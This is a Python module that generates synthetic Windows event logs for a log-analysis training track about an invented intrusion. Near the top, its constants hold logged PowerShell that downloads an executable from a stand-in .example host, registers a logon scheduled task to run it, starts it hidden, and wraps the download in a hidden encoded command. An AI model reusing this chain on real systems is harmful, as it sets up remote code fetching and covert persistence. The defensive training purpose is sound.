"""Synthetic Windows events for the Event Viewer simulator: helpers that render events the way Windows does, and the
WS-FIN-07 dataset (CDS Lab Corp, 18 November 2026) used by the Windows Event Logs track.

Everything is invented: the SIDs, GUIDs, process IDs, hashes and names belong to the CDS Lab Corp story
(app.training.labdata.cds_corp). External addresses are RFC 5737 documentation addresses and every domain ends in
.example. The PowerShell text in the logs is a plain download of a file from a non-existent .example host; it is shown
as log content only and is never executed.
"""
from __future__ import annotations

import base64
import hashlib
import uuid

from app.training.labdata import cds_corp as corp
from app.training.tracks.items import EventSet, WinEvent, WinLog

DOMAIN = corp.AD_DOMAIN
FQDN = "WS-FIN-07.cdslab.example"
LOGS_DIR = r"%SystemRoot%\System32\Winevt\Logs"

SID_SYSTEM = "S-1-5-18"
SID_NETWORK_SERVICE = "S-1-5-20"
SID_KARIMOVA = "S-1-5-21-3623811015-3361044348-30300820-1107"
LOGON_KARIMOVA = "0x3E1A2F4"
SECURITY = "Microsoft-Windows-Security-Auditing"
SYSMON = "Microsoft-Windows-Sysmon"
PS = "Microsoft-Windows-PowerShell"
SCM = "Service Control Manager"

PS_OPERATIONAL = "Microsoft-Windows-PowerShell/Operational"
SYSMON_OPERATIONAL = "Microsoft-Windows-Sysmon/Operational"
TASK_OPERATIONAL = "Microsoft-Windows-TaskScheduler/Operational"

WORD = r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"
OUTLOOK = r"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE"
CHROME = r"C:\Program Files\Google\Chrome\Application\chrome.exe"
POWERSHELL = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
EXPLORER = r"C:\Windows\explorer.exe"
USERINIT = r"C:\Windows\System32\userinit.exe"
CONHOST = r"C:\Windows\System32\conhost.exe"
ATTACHMENT_PATH = (r"C:\Users\a.karimova\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\Q7ZK2M1B"
                   "\\" + corp.ATTACHMENT["name"])

# The script blocks as PowerShell logs them (4104). Synthetic: the host is a .example name that does not exist.
DOWNLOAD_SCRIPT = (
    "$d = Join-Path $env:APPDATA 'UpdSync'\n"
    "New-Item -ItemType Directory -Path $d -Force | Out-Null\n"
    f"Invoke-WebRequest -Uri '{corp.DOWNLOAD_URL}' -OutFile (Join-Path $d 'upd_sync.exe') -UseBasicParsing"
)
TASK_SCRIPT = (
    "$a = New-ScheduledTaskAction -Execute (Join-Path $env:APPDATA 'UpdSync\\upd_sync.exe')\n"
    "$t = New-ScheduledTaskTrigger -AtLogOn -User $env:USERNAME\n"
    "Register-ScheduledTask -TaskName 'UpdSyncTask' -Action $a -Trigger $t -Force | Out-Null"
)
START_SCRIPT = "Start-Process -FilePath (Join-Path $env:APPDATA 'UpdSync\\upd_sync.exe') -WindowStyle Hidden"
ENCODED = base64.b64encode(DOWNLOAD_SCRIPT.encode("utf-16-le")).decode()
PS_COMMAND_LINE = f"powershell.exe -NoP -W Hidden -EncodedCommand {ENCODED}"


def guid(*parts: object) -> str:
    return "{" + str(uuid.uuid5(uuid.NAMESPACE_URL, "cdslab/" + "/".join(map(str, parts)))).upper() + "}"


def sha256(label: str) -> str:
    """A stand-in hash for a system binary (computed from a label, so it matches no real file)."""
    return hashlib.sha256(f"CDS Lab Corp synthetic hash: {label}".encode()).hexdigest().upper()


def hexid(n: int) -> str:
    return hex(n)


# ---------------------------------------------------------------- Security log renderers


def _subject(sid: str, name: str, domain: str, logon_id: str, title: str = "Subject") -> str:
    shown = _who(sid, name, domain)
    return (f"{title}:\n\tSecurity ID:\t\t{shown}\n\tAccount Name:\t\t{name}\n\tAccount Domain:\t\t{domain}\n"
            f"\tLogon ID:\t\t{logon_id}")


LOGON_TYPE_NAME = {2: "Interactive", 3: "Network", 4: "Batch", 5: "Service", 7: "Unlock", 8: "NetworkCleartext",
                   9: "NewCredentials", 10: "RemoteInteractive", 11: "CachedInteractive"}
NULL_SUBJECT = ("S-1-0-0", "-", "-", "0x0")
FAILURE_REASON = {"0xC0000064": "%%2313", "0xC000006A": "%%2313", "0xC0000234": "%%2307", "0xC0000072": "%%2310",
                  "0xC000006F": "%%2311", "0xC0000070": "%%2312", "0xC0000071": "%%2309", "0xC0000193": "%%2305"}
FAILURE_TEXT = {"%%2313": "Unknown user name or bad password.", "%%2307": "Account locked out.",
                "%%2310": "Account currently disabled.", "%%2311": "Account logon time restriction violation.",
                "%%2312": "User not allowed to logon at this computer.", "%%2309": "The specified account's password has expired.",
                "%%2305": "The specified user account has expired."}


def _who(sid: str, user: str, domain: str) -> str:
    return {SID_SYSTEM: "NT AUTHORITY\\SYSTEM", SID_NETWORK_SERVICE: "NT AUTHORITY\\NETWORK SERVICE",
            "S-1-0-0": "NULL SID"}.get(sid, f"{domain}\\{user}")


def _auth_details(logon_type: int, logon_process: str | None, auth: str | None, lm: str | None, key: str | None):
    """Logon process / package / NTLM version / key length as Windows fills them for each kind of logon."""
    if logon_type == 5:
        return logon_process or "Advapi  ", auth or "Negotiate", lm or "-", key or "0"
    if logon_type == 3 and (auth or "NTLM") == "NTLM":
        return logon_process or "NtLmSsp ", "NTLM", lm or "NTLM V2", key or "128"
    if logon_type == 3 and auth == "Kerberos":
        return logon_process or "Kerberos", "Kerberos", lm or "-", key or "0"
    return logon_process or "User32 ", auth or "Negotiate", lm or "-", key or "0"


def logon_4624(rid, time, *, user, domain, sid, logon_id, logon_type, process, ip="-", port="-", logon_process=None,
               auth=None, elevated="%%1843", pid=812, tid=1460, host="WS-FIN-07", workstation=None, lm=None, key=None,
               linked="0x0", proc_id=None) -> WinEvent:
    """4624. Network logons (type 3) have a NULL subject and no process; the others are reported by the host itself."""
    service = logon_type == 5
    subject = NULL_SUBJECT if logon_type == 3 else (SID_SYSTEM, f"{host}$", DOMAIN, "0x3E7")
    lp, pkg, lm_, key_ = _auth_details(logon_type, logon_process, auth, lm, key)
    ws = "-" if service else (workstation or host)
    pid_text = "0x0" if logon_type == 3 else hexid(proc_id if proc_id is not None else (pid if service else 0x2E4))
    logon_guid = "{00000000-0000-0000-0000-000000000000}" if service or pkg == "NTLM" else guid("logon", logon_id)
    data = (("SubjectUserSid", subject[0]), ("SubjectUserName", subject[1]), ("SubjectDomainName", subject[2]),
            ("SubjectLogonId", subject[3]), ("TargetUserSid", sid), ("TargetUserName", user), ("TargetDomainName", domain),
            ("TargetLogonId", logon_id), ("LogonType", str(logon_type)), ("LogonProcessName", lp),
            ("AuthenticationPackageName", pkg), ("WorkstationName", ws), ("LogonGuid", logon_guid),
            ("TransmittedServices", "-"), ("LmPackageName", lm_), ("KeyLength", key_), ("ProcessId", pid_text),
            ("ProcessName", process), ("IpAddress", ip), ("IpPort", port), ("ImpersonationLevel", "%%1833"),
            ("RestrictedAdminMode", "%%1843" if logon_type == 10 else "-"), ("TargetOutboundUserName", "-"),
            ("TargetOutboundDomainName", "-"), ("VirtualAccount", "%%1843"), ("TargetLinkedLogonId", linked),
            ("ElevatedToken", elevated))
    msg = ("An account was successfully logged on.\n\n" + _subject(*subject) + "\n\n"
           f"Logon Information:\n\tLogon Type:\t\t{logon_type}\n"
           f"\tRestricted Admin Mode:\t{'No' if logon_type == 10 else '-'}\n\tVirtual Account:\t\tNo\n"
           f"\tElevated Token:\t\t{'Yes' if elevated == '%%1842' else 'No'}\n\n"
           "Impersonation Level:\t\tImpersonation\n\n"
           f"New Logon:\n\tSecurity ID:\t\t{_who(sid, user, domain)}\n\tAccount Name:\t\t{user}\n\tAccount Domain:\t\t{domain}\n"
           f"\tLogon ID:\t\t{logon_id}\n\tLinked Logon ID:\t\t{linked}\n\tNetwork Account Name:\t-\n\tNetwork Account Domain:\t-\n"
           f"\tLogon GUID:\t\t{logon_guid}\n\n"
           f"Process Information:\n\tProcess ID:\t\t{pid_text}\n\tProcess Name:\t\t{process}\n\n"
           f"Network Information:\n\tWorkstation Name:\t{ws}\n\tSource Network Address:\t{ip}\n\tSource Port:\t\t{port}\n\n"
           f"Detailed Authentication Information:\n\tLogon Process:\t\t{lp.strip()}\n\tAuthentication Package:\t{pkg}\n"
           f"\tTransited Services:\t-\n\tPackage Name (NTLM only):\t{lm_}\n\tKey Length:\t\t{key_}\n\n"
           "This event is generated when a logon session is created. It is generated on the computer that was accessed.")
    return WinEvent(rid, time, "Security", SECURITY, 4624, 0, "Logon", msg, data, "Audit Success", pid=pid, tid=tid,
                    version=2, task_num=12544)


def failed_4625(rid, time, *, user, logon_type, status="0xC000006D", sub="0xC000006A", ip="127.0.0.1", port="0",
                host="WS-FIN-07", workstation=None, auth=None, tid=1544) -> WinEvent:
    """4625. For a network (NTLM) failure the subject is NULL and there is no caller process."""
    network = logon_type == 3
    subject = NULL_SUBJECT if network else (SID_SYSTEM, f"{host}$", DOMAIN, "0x3E7")
    lp, pkg, _lm, key_ = _auth_details(logon_type, None, auth, None, None)
    reason = FAILURE_REASON.get(sub) or FAILURE_REASON.get(status, "%%2313")
    pid_text, pname = ("0x0", "-") if network else ("0x2e4", r"C:\Windows\System32\svchost.exe")
    ws = workstation or host
    data = (("SubjectUserSid", subject[0]), ("SubjectUserName", subject[1]), ("SubjectDomainName", subject[2]),
            ("SubjectLogonId", subject[3]), ("TargetUserSid", "S-1-0-0"), ("TargetUserName", user), ("TargetDomainName", DOMAIN),
            ("Status", status), ("FailureReason", reason), ("SubStatus", sub), ("LogonType", str(logon_type)),
            ("LogonProcessName", lp), ("AuthenticationPackageName", pkg), ("WorkstationName", ws),
            ("TransmittedServices", "-"), ("LmPackageName", "-"), ("KeyLength", "0"), ("ProcessId", pid_text),
            ("ProcessName", pname), ("IpAddress", ip), ("IpPort", port))
    msg = ("An account failed to log on.\n\n" + _subject(*subject) + "\n\n"
           f"Logon Type:\t\t\t{logon_type}\n\n"
           f"Account For Which Logon Failed:\n\tSecurity ID:\t\tNULL SID\n\tAccount Name:\t\t{user}\n\tAccount Domain:\t\t{DOMAIN}\n\n"
           f"Failure Information:\n\tFailure Reason:\t\t{FAILURE_TEXT[reason]}\n\tStatus:\t\t\t{status}\n"
           f"\tSub Status:\t\t{sub}\n\n"
           f"Process Information:\n\tCaller Process ID:\t{pid_text}\n\tCaller Process Name:\t{pname}\n\n"
           f"Network Information:\n\tWorkstation Name:\t{ws}\n\tSource Network Address:\t{ip}\n\tSource Port:\t\t{port}\n\n"
           f"Detailed Authentication Information:\n\tLogon Process:\t\t{lp}\n\tAuthentication Package:\t{pkg}\n"
           "\tTransited Services:\t-\n\tPackage Name (NTLM only):\t-\n\tKey Length:\t\t0\n\n"
           "This event is generated when a logon request fails. It is generated on the computer where access was attempted.")
    return WinEvent(rid, time, "Security", SECURITY, 4625, 0, "Logon", msg, data, "Audit Failure", pid=812, tid=tid,
                    version=0, task_num=12544)


def logoff_4634(rid, time, *, user, sid, logon_id, logon_type, domain=DOMAIN) -> WinEvent:
    data = (("TargetUserSid", sid), ("TargetUserName", user), ("TargetDomainName", domain), ("TargetLogonId", logon_id),
            ("LogonType", str(logon_type)))
    msg = ("An account was logged off.\n\n"
           f"Subject:\n\tSecurity ID:\t\t{_who(sid, user, domain)}\n\tAccount Name:\t\t{user}\n\tAccount Domain:\t\t{domain}\n"
           f"\tLogon ID:\t\t{logon_id}\n\nLogon Type:\t\t\t{logon_type}\n\n"
           "This event is generated when a logon session is destroyed. It may be positively correlated with a logon event "
           "using the Logon ID value. Logon IDs are only unique between reboots on the same computer.")
    return WinEvent(rid, time, "Security", SECURITY, 4634, 0, "Logoff", msg, data, "Audit Success", pid=812, tid=1460,
                    task_num=12545)


def logoff_4647(rid, time, *, user, sid, logon_id, domain=DOMAIN) -> WinEvent:
    data = (("TargetUserSid", sid), ("TargetUserName", user), ("TargetDomainName", domain), ("TargetLogonId", logon_id))
    msg = ("User initiated logoff:\n\n"
           f"Subject:\n\tSecurity ID:\t\t{_who(sid, user, domain)}\n\tAccount Name:\t\t{user}\n\tAccount Domain:\t\t{domain}\n"
           f"\tLogon ID:\t\t{logon_id}\n\n"
           "This event is generated when a logoff is initiated. No further user-initiated activity can occur. "
           "This event can be interpreted as a logoff event.")
    return WinEvent(rid, time, "Security", SECURITY, 4647, 0, "Logoff", msg, data, "Audit Success", pid=812, tid=1460,
                    task_num=12545)


def explicit_4648(rid, time, *, user, sid, logon_id, target_user, target_domain, target_server, process, proc_id,
                  ip="-", port="-", host="WS-FIN-07") -> WinEvent:
    data = (("SubjectUserSid", sid), ("SubjectUserName", user), ("SubjectDomainName", DOMAIN), ("SubjectLogonId", logon_id),
            ("LogonGuid", "{00000000-0000-0000-0000-000000000000}"), ("TargetUserName", target_user),
            ("TargetDomainName", target_domain), ("TargetLogonGuid", "{00000000-0000-0000-0000-000000000000}"),
            ("TargetServerName", target_server), ("TargetInfo", target_server), ("ProcessId", hexid(proc_id)),
            ("ProcessName", process), ("IpAddress", ip), ("IpPort", port))
    msg = ("A logon was attempted using explicit credentials.\n\n" + _subject(sid, user, DOMAIN, logon_id) + "\n"
           "\tLogon GUID:\t\t{00000000-0000-0000-0000-000000000000}\n\n"
           f"Account Whose Credentials Were Used:\n\tAccount Name:\t\t{target_user}\n\tAccount Domain:\t\t{target_domain}\n"
           "\tLogon GUID:\t\t{00000000-0000-0000-0000-000000000000}\n\n"
           f"Target Server:\n\tTarget Server Name:\t{target_server}\n\tAdditional Information:\t{target_server}\n\n"
           f"Process Information:\n\tProcess ID:\t\t{hexid(proc_id)}\n\tProcess Name:\t\t{process}\n\n"
           f"Network Information:\n\tNetwork Address:\t{ip}\n\tPort:\t\t\t{port}\n\n"
           "This event is generated when a process attempts to log on an account by explicitly specifying that account's "
           "credentials.")
    return WinEvent(rid, time, "Security", SECURITY, 4648, 0, "Logon", msg, data, "Audit Success", pid=812, tid=1460,
                    task_num=12544)


def session_47xx(rid, time, eid, *, user, sid, logon_id, session, client, client_ip) -> WinEvent:
    """4778 (session reconnected) / 4779 (session disconnected): RDP and fast user switching."""
    title = {4778: "A session was reconnected to a Window Station.", 4779: "A session was disconnected from a Window Station."}[eid]
    data = (("AccountName", user), ("AccountDomain", DOMAIN), ("LogonID", logon_id), ("SessionName", session),
            ("ClientName", client), ("ClientAddress", client_ip))
    msg = (f"{title}\n\nSubject:\n\tAccount Name:\t\t{user}\n\tAccount Domain:\t\t{DOMAIN}\n\tLogon ID:\t\t{logon_id}\n\n"
           f"Session:\n\tSession Name:\t\t{session}\n\nAdditional Information:\n\tClient Name:\t\t{client}\n"
           f"\tClient Address:\t\t{client_ip}\n\n"
           "This event is generated when a user reconnects to an existing Terminal Services session, or when a user "
           "switches to an existing desktop using Fast User Switching." if eid == 4778 else
           f"{title}\n\nSubject:\n\tAccount Name:\t\t{user}\n\tAccount Domain:\t\t{DOMAIN}\n\tLogon ID:\t\t{logon_id}\n\n"
           f"Session:\n\tSession Name:\t\t{session}\n\nAdditional Information:\n\tClient Name:\t\t{client}\n"
           f"\tClient Address:\t\t{client_ip}\n\n"
           "This event is generated when a user disconnects from an existing Terminal Services session, or when a user "
           "switches away from an existing desktop using Fast User Switching.")
    return WinEvent(rid, time, "Security", SECURITY, eid, 0, "Other Logon/Logoff Events", msg, data, "Audit Success",
                    pid=812, tid=1460, task_num=12551)


def share_5140(rid, time, *, user, sid, logon_id, ip, port, share, path) -> WinEvent:
    data = (("SubjectUserSid", sid), ("SubjectUserName", user), ("SubjectDomainName", DOMAIN), ("SubjectLogonId", logon_id),
            ("ObjectType", "File"), ("IpAddress", ip), ("IpPort", port), ("ShareName", share), ("ShareLocalPath", path),
            ("AccessMask", "0x1"), ("AccessList", "%%4416\n\t\t\t\t"))
    msg = ("A network share object was accessed.\n\n" + _subject(sid, user, DOMAIN, logon_id) + "\n\n"
           f"Network Information:\n\tObject Type:\t\tFile\n\tSource Address:\t\t{ip}\n\tSource Port:\t\t{port}\n\n"
           f"Share Information:\n\tShare Name:\t\t{share}\n\tShare Path:\t\t{path}\n\n"
           "Access Request Information:\n\tAccess Mask:\t\t0x1\n\tAccesses:\t\tReadData (or ListDirectory)")
    return WinEvent(rid, time, "Security", SECURITY, 5140, 0, "File Share", msg, data, "Audit Success", pid=4, tid=6604,
                    version=1, task_num=12808)


LSM = "Microsoft-Windows-TerminalServices-LocalSessionManager"
LSM_OPERATIONAL = LSM + "/Operational"
_LSM_TEXT = {21: "Remote Desktop Services: Session logon succeeded:", 22: "Remote Desktop Services: Shell start notification received:",
             23: "Remote Desktop Services: Session logoff succeeded:", 24: "Remote Desktop Services: Session has been disconnected:",
             25: "Remote Desktop Services: Session reconnection succeeded:"}


def lsm(rid, time, eid, *, user, session, source) -> WinEvent:
    data = (("User", f"{DOMAIN}\\{user}"), ("SessionID", str(session)))
    msg = f"{_LSM_TEXT[eid]}\n\nUser: {DOMAIN}\\{user}\nSession ID: {session}"
    if eid != 23:                                   # logoff (23) carries no source address
        data += (("Address", source),)
        msg += f"\nSource Network Address: {source}"
    return WinEvent(rid, time, LSM_OPERATIONAL, LSM, eid, 4, "None", msg, data, "0x1000000000000000",
                    user="NT AUTHORITY\\SYSTEM", sid=SID_SYSTEM, pid=1188, tid=2340)


def special_4672(rid, time, *, user, sid, logon_id, domain="NT AUTHORITY") -> WinEvent:
    privs = ("SeAssignPrimaryTokenPrivilege\n\t\t\tSeTcbPrivilege\n\t\t\tSeSecurityPrivilege\n\t\t\tSeTakeOwnershipPrivilege\n"
             "\t\t\tSeLoadDriverPrivilege\n\t\t\tSeBackupPrivilege\n\t\t\tSeRestorePrivilege\n\t\t\tSeDebugPrivilege\n"
             "\t\t\tSeAuditPrivilege\n\t\t\tSeSystemEnvironmentPrivilege\n\t\t\tSeImpersonatePrivilege\n"
             "\t\t\tSeDelegateSessionUserImpersonatePrivilege")
    data = (("SubjectUserSid", sid), ("SubjectUserName", user), ("SubjectDomainName", domain),
            ("SubjectLogonId", logon_id), ("PrivilegeList", privs))
    msg = ("Special privileges assigned to new logon.\n\n" + _subject(sid, user, domain, logon_id) +
           f"\n\nPrivileges:\t\t{privs}")
    return WinEvent(rid, time, "Security", SECURITY, 4672, 0, "Special Logon", msg, data, "Audit Success", pid=812,
                    tid=1460, task_num=12548)


def process_4688(rid, time, *, image, pid, parent, ppid, user="a.karimova", sid=SID_KARIMOVA, logon_id=LOGON_KARIMOVA,
                 command_line="", elevation="%%1938", label="S-1-16-8192") -> WinEvent:
    elevation_text = {"%%1936": "TokenElevationTypeDefault (1)", "%%1937": "TokenElevationTypeFull (2)",
                      "%%1938": "TokenElevationTypeLimited (3)"}[elevation]
    label_text = {"S-1-16-8192": "Mandatory Label\\Medium Mandatory Level", "S-1-16-12288": "Mandatory Label\\High Mandatory Level",
                  "S-1-16-16384": "Mandatory Label\\System Mandatory Level"}[label]
    data = (("SubjectUserSid", sid), ("SubjectUserName", user), ("SubjectDomainName", DOMAIN), ("SubjectLogonId", logon_id),
            ("NewProcessId", hexid(pid)), ("NewProcessName", image), ("TokenElevationType", elevation),
            ("ProcessId", hexid(ppid)), ("CommandLine", command_line), ("TargetUserSid", "S-1-0-0"), ("TargetUserName", "-"),
            ("TargetDomainName", "-"), ("TargetLogonId", "0x0"), ("ParentProcessName", parent), ("MandatoryLabel", label))
    msg = ("A new process has been created.\n\n" + _subject(sid, user, DOMAIN, logon_id, "Creator Subject") + "\n\n"
           "Target Subject:\n\tSecurity ID:\t\tNULL SID\n\tAccount Name:\t\t-\n\tAccount Domain:\t\t-\n\tLogon ID:\t\t0x0\n\n"
           f"Process Information:\n\tNew Process ID:\t\t{hexid(pid)}\n\tNew Process Name:\t{image}\n"
           f"\tToken Elevation Type:\t{elevation_text}\n\tMandatory Label:\t\t{label_text}\n"
           f"\tCreator Process ID:\t{hexid(ppid)}\n\tCreator Process Name:\t{parent}\n\tProcess Command Line:\t{command_line}\n\n"
           "Token Elevation Type indicates the type of token that was assigned to the new process in accordance with User "
           "Account Control policy.")
    return WinEvent(rid, time, "Security", SECURITY, 4688, 0, "Process Creation", msg, data, "Audit Success", pid=4,
                    tid=7720, version=2, task_num=13312)


def process_4689(rid, time, *, image, pid, user="a.karimova", sid=SID_KARIMOVA, logon_id=LOGON_KARIMOVA,
                 status="0x0") -> WinEvent:
    data = (("SubjectUserSid", sid), ("SubjectUserName", user), ("SubjectDomainName", DOMAIN), ("SubjectLogonId", logon_id),
            ("Status", status), ("ProcessId", hexid(pid)), ("ProcessName", image))
    msg = ("A process has exited.\n\n" + _subject(sid, user, DOMAIN, logon_id) + "\n\n"
           f"Process Information:\n\tProcess ID:\t{hexid(pid)}\n\tProcess Name:\t{image}\n\tExit Status:\t{status}")
    return WinEvent(rid, time, "Security", SECURITY, 4689, 0, "Process Termination", msg, data, "Audit Success", pid=4,
                    tid=7720, task_num=13313)


def task_4698(rid, time, *, name, command, user="a.karimova", sid=SID_KARIMOVA, logon_id=LOGON_KARIMOVA) -> WinEvent:
    content = ('<?xml version="1.0" encoding="UTF-16"?>\n'
               '<Task version="1.4" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">\n'
               f'  <RegistrationInfo><URI>{name}</URI></RegistrationInfo>\n'
               f'  <Triggers><LogonTrigger><Enabled>true</Enabled><UserId>{DOMAIN}\\{user}</UserId></LogonTrigger></Triggers>\n'
               f'  <Principals><Principal id="Author"><UserId>{sid}</UserId><LogonType>InteractiveToken</LogonType></Principal></Principals>\n'
               f'  <Actions Context="Author"><Exec><Command>{command}</Command></Exec></Actions>\n'
               '</Task>')
    data = (("SubjectUserSid", sid), ("SubjectUserName", user), ("SubjectDomainName", DOMAIN), ("SubjectLogonId", logon_id),
            ("TaskName", name), ("TaskContent", content), ("ClientProcessStartKey", "4503599627370561"),
            ("ClientProcessId", "7996"), ("ParentProcessId", "6688"), ("RpcCallClientLocality", "0"), ("FQDN", FQDN))
    msg = ("A scheduled task was created.\n\n" + _subject(sid, user, DOMAIN, logon_id) + "\n\n"
           f"Task Information:\n\tTask Name: \t\t{name}\n\tTask Content: \t\t{content}\n\n"
           "Other Information:\n\tProcessCreationTime: \t\t4503599627370561\n\tClientProcessId: \t\t\t7996\n"
           "\tParentProcessId: \t\t\t6688\n\tFQDN: \t\t0")
    return WinEvent(rid, time, "Security", SECURITY, 4698, 0, "Other Object Access Events", msg, data, "Audit Success",
                    pid=1284, tid=5520, version=1, task_num=12804)


# ---------------------------------------------------------------- Sysmon renderers (Sysmon writes "Name: value" lines)


SYSMON_TASK = {1: ("Process Create (rule: ProcessCreate)", "Process Create"),
               3: ("Network connection detected (rule: NetworkConnect)", "Network connection detected"),
               5: ("Process terminated (rule: ProcessTerminate)", "Process terminated"),
               7: ("Image loaded (rule: ImageLoad)", "Image loaded"),
               10: ("Process accessed (rule: ProcessAccess)", "Process accessed"),
               11: ("File created (rule: FileCreate)", "File created"),
               13: ("Registry value set (rule: RegistryEvent)", "Registry value set"),
               22: ("Dns query (rule: DnsQuery)", "Dns query"),
               26: ("File Delete logged (rule: FileDeleteDetected)", "File Delete logged")}
SYSMON_VERSION = {1: 5, 3: 5, 5: 3, 7: 3, 10: 3, 11: 2, 13: 2, 22: 5, 26: 5}
KARIMOVA = f"{DOMAIN}\\a.karimova"
SYSTEM_ACCOUNT = "NT AUTHORITY\\SYSTEM"


def sysmon(rid, time, eid, fields: tuple[tuple[str, str], ...], version=None) -> WinEvent:
    task, title = SYSMON_TASK[eid]
    msg = f"{title}:\n" + "\n".join(f"{k}: {v}" for k, v in fields)
    return WinEvent(rid, time, SYSMON_OPERATIONAL, SYSMON, eid, 4, task, msg, fields, "0x8000000000000000",
                    user="NT AUTHORITY\\SYSTEM", sid=SID_SYSTEM, pid=2788, tid=3420,
                    version=SYSMON_VERSION[eid] if version is None else version, task_num=eid)


def _utc(time: str) -> str:
    return time.replace("T", " ").rstrip("Z")


def sysmon_process(rid, time, *, image, pid, cmd, parent, ppid, parent_cmd, desc, product="Microsoft® Windows® Operating System",
                   company="Microsoft Corporation", original, version_text, cwd=r"C:\Users\a.karimova\Documents\\",
                   user=KARIMOVA, integrity="Medium", hashes="", logon_id=LOGON_KARIMOVA, session="1",
                   parent_user=None) -> WinEvent:
    return sysmon(rid, time, 1, (
        ("RuleName", "-"), ("UtcTime", _utc(time)), ("ProcessGuid", guid("proc", pid)), ("ProcessId", str(pid)), ("Image", image),
        ("FileVersion", version_text), ("Description", desc), ("Product", product), ("Company", company),
        ("OriginalFileName", original), ("CommandLine", cmd), ("CurrentDirectory", cwd.replace("\\\\", "\\")),
        ("User", user), ("LogonGuid", guid("logon", logon_id)), ("LogonId", logon_id), ("TerminalSessionId", session),
        ("IntegrityLevel", integrity), ("Hashes", f"SHA256={hashes or sha256(image)}"), ("ParentProcessGuid", guid("proc", ppid)),
        ("ParentProcessId", str(ppid)), ("ParentImage", parent), ("ParentCommandLine", parent_cmd),
        ("ParentUser", parent_user or user)))


def sysmon_network(rid, time, *, image, pid, proto, src_port, dst_ip, dst_port, dst_host="-", user=KARIMOVA,
                   src_ip="10.20.30.47") -> WinEvent:
    return sysmon(rid, time, 3, (
        ("RuleName", "-"), ("UtcTime", _utc(time)), ("ProcessGuid", guid("proc", pid)), ("ProcessId", str(pid)), ("Image", image),
        ("User", user), ("Protocol", proto), ("Initiated", "true"), ("SourceIsIpv6", "false"),
        ("SourceIp", src_ip), ("SourceHostname", FQDN), ("SourcePort", str(src_port)), ("SourcePortName", "-"),
        ("DestinationIsIpv6", "false"), ("DestinationIp", dst_ip), ("DestinationHostname", dst_host),
        ("DestinationPort", str(dst_port)),
        ("DestinationPortName", {80: "http", 443: "https", 445: "microsoft-ds", 5985: "wsman"}.get(dst_port, "-"))))


def sysmon_dns(rid, time, *, image, pid, query, result, user=KARIMOVA) -> WinEvent:
    return sysmon(rid, time, 22, (
        ("RuleName", "-"), ("UtcTime", _utc(time)), ("ProcessGuid", guid("proc", pid)), ("ProcessId", str(pid)),
        ("QueryName", query), ("QueryStatus", "0"), ("QueryResults", f"::ffff:{result};"), ("Image", image), ("User", user)))


def sysmon_file(rid, time, *, image, pid, target, user=KARIMOVA) -> WinEvent:
    return sysmon(rid, time, 11, (
        ("RuleName", "-"), ("UtcTime", _utc(time)), ("ProcessGuid", guid("proc", pid)), ("ProcessId", str(pid)),
        ("Image", image), ("TargetFilename", target), ("CreationUtcTime", _utc(time)), ("User", user)))


def sysmon_terminate(rid, time, *, image, pid, user=KARIMOVA) -> WinEvent:
    return sysmon(rid, time, 5, (
        ("RuleName", "-"), ("UtcTime", _utc(time)), ("ProcessGuid", guid("proc", pid)), ("ProcessId", str(pid)),
        ("Image", image), ("User", user)))


def sysmon_image(rid, time, *, image, pid, loaded, version_text, desc, original, product="Microsoft (R) Windows (R) Operating System",
                 signed="true", signature="Microsoft Windows", user=KARIMOVA) -> WinEvent:
    return sysmon(rid, time, 7, (
        ("RuleName", "-"), ("UtcTime", _utc(time)), ("ProcessGuid", guid("proc", pid)), ("ProcessId", str(pid)),
        ("Image", image), ("ImageLoaded", loaded), ("FileVersion", version_text), ("Description", desc),
        ("Product", product), ("Company", "Microsoft Corporation"), ("OriginalFileName", original),
        ("Hashes", f"SHA256={sha256(loaded)}"), ("Signed", signed), ("Signature", signature),
        ("SignatureStatus", "Valid"), ("User", user)))


def sysmon_access(rid, time, *, source, spid, stid, target, tpid, access, trace, source_user, target_user) -> WinEvent:
    return sysmon(rid, time, 10, (
        ("RuleName", "-"), ("UtcTime", _utc(time)), ("SourceProcessGUID", guid("proc", spid)), ("SourceProcessId", str(spid)),
        ("SourceThreadId", str(stid)), ("SourceImage", source), ("TargetProcessGUID", guid("proc", tpid)),
        ("TargetProcessId", str(tpid)), ("TargetImage", target), ("GrantedAccess", access), ("CallTrace", trace),
        ("SourceUser", source_user), ("TargetUser", target_user)))


def sysmon_registry(rid, time, *, image, pid, key, details, user=SYSTEM_ACCOUNT) -> WinEvent:
    return sysmon(rid, time, 13, (
        ("RuleName", "-"), ("EventType", "SetValue"), ("UtcTime", _utc(time)), ("ProcessGuid", guid("proc", pid)),
        ("ProcessId", str(pid)), ("Image", image), ("TargetObject", key), ("Details", details), ("User", user)))


def sysmon_delete(rid, time, *, image, pid, target, hashes, executable, user=KARIMOVA) -> WinEvent:
    return sysmon(rid, time, 26, (
        ("RuleName", "-"), ("UtcTime", _utc(time)), ("ProcessGuid", guid("proc", pid)), ("ProcessId", str(pid)),
        ("User", user), ("Image", image), ("TargetFilename", target), ("Hashes", f"SHA256={hashes}"),
        ("IsExecutable", "true" if executable else "false")))


# ---------------------------------------------------------------- System / Application / PowerShell renderers


def system(rid, time, provider, eid, level, task, message, data=(), *, user="N/A", sid="", pid=4, tid=0, keywords="Classic") -> WinEvent:
    return WinEvent(rid, time, "System", provider, eid, level, task, message, tuple(data), keywords, user, sid, pid, tid)


def service_state(rid, time, name, state) -> WinEvent:
    return system(rid, time, SCM, 7036, 4, "None", f"The {name} service entered the {state} state.",
                  (("param1", name), ("param2", state)), pid=812, tid=900)


def application(rid, time, provider, eid, level, task, message, data=(), *, user="N/A", sid="") -> WinEvent:
    return WinEvent(rid, time, "Application", provider, eid, level, task, message, tuple(data), "Classic", user, sid, 0, 0)


def script_block(rid, time, text, *, path="", level=3, user=f"{DOMAIN}\\a.karimova", sid=SID_KARIMOVA, pid=7996) -> WinEvent:
    sb_id = guid("scriptblock", rid)
    msg = f"Creating Scriptblock text (1 of 1):\n{text}\n\nScriptBlock ID: {sb_id[1:-1].lower()}\nPath: {path}"
    data = (("MessageNumber", "1"), ("MessageTotal", "1"), ("ScriptBlockText", text), ("ScriptBlockId", sb_id[1:-1].lower()),
            ("Path", path))
    return WinEvent(rid, time, PS_OPERATIONAL, PS, 4104, level, "Execute a Remote Command", msg, data, "0x0", user, sid,
                    pid, 6120, 1, 2, "On create calls")


